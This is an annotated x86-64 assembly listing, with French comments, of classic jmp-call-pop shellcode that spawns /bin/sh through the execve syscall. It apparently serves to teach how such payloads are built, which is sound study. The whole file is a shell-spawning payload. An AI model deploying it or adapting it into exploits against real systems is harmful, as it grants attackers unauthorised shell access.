section .text
  global _start
    _start:
    	BITS 64
    	jmp short two       ; Saut inconditionnel vers l'étiquette 'two' (pour passer par-dessus la chaîne)
    
    one:
    	pop rbx             ; Récupère l'adresse de retour (qui pointe vers '/bin/sh') dans rbx

    	mov [rbx+8],  rbx   ; Stocke l'adresse de '/bin/sh' à rbx + 8 (sert d'argv[0])
    	mov rax, 0x00       ; Met rax à 0
    	mov [rbx+16], rax   ; Stocke NULL à rbx + 16 (sert de fin de tableau argv[1])

    	mov rdi, rbx        ; 1er argument d'execve : pointeur vers le chemin ('/bin/sh')
    	lea rsi, [rbx+8]    ; 2e argument d'execve : pointeur vers le tableau argv ([&/bin/sh, NULL])
    	mov rdx, 0x00       ; 3e argument d'execve : envp = NULL (0x00)
    	mov rax, 59         ; Numéro de syscall pour sys_execve (59)
    	syscall             ; Exécute execve("/bin/sh", [&/bin/sh, NULL], NULL)

    two:
    	call one                                                        
    	db '/bin/sh', 0x00  ; Chaîne intégrée terminée par un octet nul (0x00)
    	db 'AAAAAAAA'       ; Espace réservé pour argv[0] (écrasé dynamiquement par rbx)
    	db 'BBBBBBBB'       ; Espace réservé pour argv[1] / terminateur NULL